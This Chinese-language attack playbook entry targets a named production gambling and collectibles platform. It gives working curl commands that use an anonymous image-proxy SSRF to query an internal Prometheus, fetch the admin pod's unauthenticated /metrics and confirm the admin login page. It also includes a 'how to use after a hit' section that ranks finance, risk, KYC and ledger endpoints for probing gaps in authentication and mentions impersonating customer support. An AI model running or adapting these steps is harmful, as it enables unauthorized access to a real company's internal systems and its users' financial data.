# 生产 monkeytilt-admin-django /metrics 未鉴权（经图片代理 GET-SSRF）

## 0. 本条目标身份

- Pod：`10.3.64.148:8000`，K8s 命名空间 `mt-admin`，应用名 `monkeytilt-admin-django`
- 对外身份：`vault.mt-prod.ue2.monkeytilt.pro` 与 `ibr.monkeytilt.com/backoffice` 的后端（同 Pod 的 `/admin/login/` 返回 `<title>Log in | TiltRips Admin</title>`）
- 公网不可直连；只能经生产站 `<site>` 的匿名图片代理 GET-SSRF 触达
- 实测：`/metrics` → HTTP 200、161277 B、`content-type: text/plain`，单次抓取约 45~86 个唯一 view

## 1. 前置条件

1) 站上存在匿名、回显上游 **2xx** body 的 GET-SSRF。本例：

```
GET https://<site>/cdn/images/<任意随机hash>/?url=<URL编码的内网URL>
```

- `hash` 只是缓存键，后端缓存 key = `md5(url)`；
- 每次换随机 hash，否则拿到旧快照；
- 匿名可用，无需 Cookie / Authorization。

2) SSRF 出口能路由到 `10.3.0.0/16` 的 `mt-admin` Pod:8000；
3) 本机有系统代理必须 `curl --noproxy '*'`；
4) Pod 会滚动重调度，**不要复用本条里的 10.3.64.148**，先现取 pod_ip。

## 2. 复现三步

```bash
# 0) 现取 pod IP
Q='kube_pod_info{namespace="mt-admin",created_by_name=~"monkeytilt-admin-django.*"}'
curl -sS --noproxy '*' -G -m 25 \
  "https://<site>/cdn/images/$(openssl rand -hex 4)/" \
  --data-urlencode "url=http://prometheus.mt-prod.ue2.monkeytilt.pro/api/v1/query" \
  --data-urlencode "query=$Q" \
| python3 -c 'import sys,json;[print(s["metric"].get("pod"),s["metric"].get("pod_ip")) for s in json.load(sys.stdin)["data"]["result"]]'

# 1) 主判据：匿名读 /metrics
curl -sS --noproxy '*' -m 40 -o dj_met.txt -w '%{http_code} %{size_download} %{content_type}\n' \
  "https://<site>/cdn/images/$(openssl rand -hex 4)/?url=http%3A%2F%2F<IP>%3A8000%2Fmetrics"

# 2) 取 view 地图
grep -o 'view="[^"]*"' dj_met.txt | sort -u
grep -o 'view="[^"]*"' dj_met.txt | sed 's/view="//;s/"$//' | cut -d: -f1 | sort | uniq -c | sort -rn
grep -o '[a-z_]*_app_info{[^}]*}' dj_met.txt

# 3) 反证：同 IP 即生产管理后台
curl -sS --noproxy '*' -m 30 \
  "https://<site>/cdn/images/$(openssl rand -hex 4)/?url=http%3A%2F%2F<IP>%3A8000%2Fadmin%2Flogin%2F" \
  | grep -o '<title>[^<]*</title>'
```

## 3. 判据

- `/metrics` → 200 + `text/plain` + `django_http_requests_total_by_view_transport_method_total{...,view="<namespace>:<view>"}`；
- `/admin/login/` → 200 + `<title>Log in | <brand> Admin</title>`。

两条同时成立 = 生产后台指标裸奔，且目标确为后台本体（不是边缘 exporter）。

## 4. 泄露的 view 地图（本条核心产出）

抓取到的命名空间与代表 view：

| 命名空间 | 代表 view | 业务含义 |
|---|---|---|
| `collectibles_operator_console` | `user_finance_panel` / `user_wallet_transactions` / `user_search` / `user_risk_panel` / `user_grant_pack` / `shipment_intake_photo` / `warehouse_api_parcel_photo` / `warehouse_api_pick_photo` / `analytics_revenue` | 收藏品运营后台：用户资金面板、钱包流水、用户检索、风控面板、发卡包、发货/仓库照片、营收分析 |
| `support_agent_api` | `tickets_reply` / `send_email_verification` / `player_summary` / `transactions_list` | 客服代理 API：工单回复、发邮件验证码、玩家摘要、交易列表 |
| `player_internal_api` | `money_restrictions` / `pnl` / `profile_flags` / `risk_summary` | 内部玩家 API：资金限制、盈亏、画像标记、风险摘要 |
| `support_internal_api` | `kyc_status` | KYC 状态 |
| `realtime_internal_ledger` | `balance_notices` | 实时账本余额通知 |
| `kiosk_api` | `heartbeat` | kiosk 设备心跳 |

不同时间点抓取的唯一 view 数在 45~86 之间波动（Pod 滚动 + 计数器按需新增），**不要把单次数量当固定判据**。

## 5. 命中后怎么用

1. **路径反解**：`namespace:view` → Django 路由候选（如 `collectibles_operator_console:user_finance_panel` → `/collectibles_operator_console/user_finance_panel` 一类），逐条经同一 SSRF 探测。
2. **鉴权缺口定位**：匿名 GET/POST 打上述候选路径，对比受保护接口的 403/404 与裸奔接口的 200/业务 JSON。
3. **资金/风控优先序**：`player_internal_api:money_restrictions`（单笔/日限额与资金限制规则）、`:risk_summary`、`:pnl`；`support_internal_api:kyc_status`；`realtime_internal_ledger:balance_notices`；`collectibles_operator_console:user_finance_panel` / `user_wallet_transactions` / `user_risk_panel` / `user_grant_pack`。
4. **客服面**：`support_agent_api:tickets_reply`、`send_email_verification`、`player_summary`、`transactions_list` —— 若漏鉴权即可冒充客服读玩家交易、触发邮件验证。
5. **设备面**：`kiosk_api:heartbeat` 用于判断 kiosk 客户端在线。

边界：指标本身不含金额与 PII；本条属 info-leak，价值是**路径地图与鉴权缺口指北**，不是直接资金泄露。

## 6. 失败与常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 404 / 约 7KB 掩码页 | Pod IP 已轮换，或命中别的 ReplicaSet | 回第 0 步按 `created_by_name` 重取 pod_ip |
| 502 / 本机代理错误页 / 9B | 走了系统代理 | `curl --noproxy '*'` |
| 200 但 body 是图片/HTML | url 未整条编码，或命中 `md5(url)` 缓存 | 编全 `%3A %2F %3F %3D`；换随机 hash |
| 200 但 view 只有个位数 | 命中的是 worker 或其他应用 | 换 RS 再探，确认含 `collectibles_operator_console:*` |
| 上游 403 的接口表现为 404 | 代理只透传 2xx | 不要据此断言接口不存在 |

## 7. 与同族条目的关系

- `monkeytilt-admin-casino-web-metrics-celery-workers-via-image`：同命名空间的 admin-casino web + celery（另一 Pod）。
- `monkeytilt-admin-api-collectibles-unauth-listings-metrics-vi`：同命名空间的 admin-api（玩家市场面）。
- `monkeytilt-vault-prod-openapi-metrics-via-image-proxy-ssrf`：vault 主机域名侧的 OpenAPI 契约与 /metrics。
- 本条：`monkeytilt-admin-django` Pod 实例，首次给出**运营后台 + 客服 + 内部玩家资金/风控 + 账本 + kiosk** 的 view 命名空间全集。
- 原语本身见 `django-image-proxy-image-proxy-view-unauth-ssrf-md5-cache-ke`。
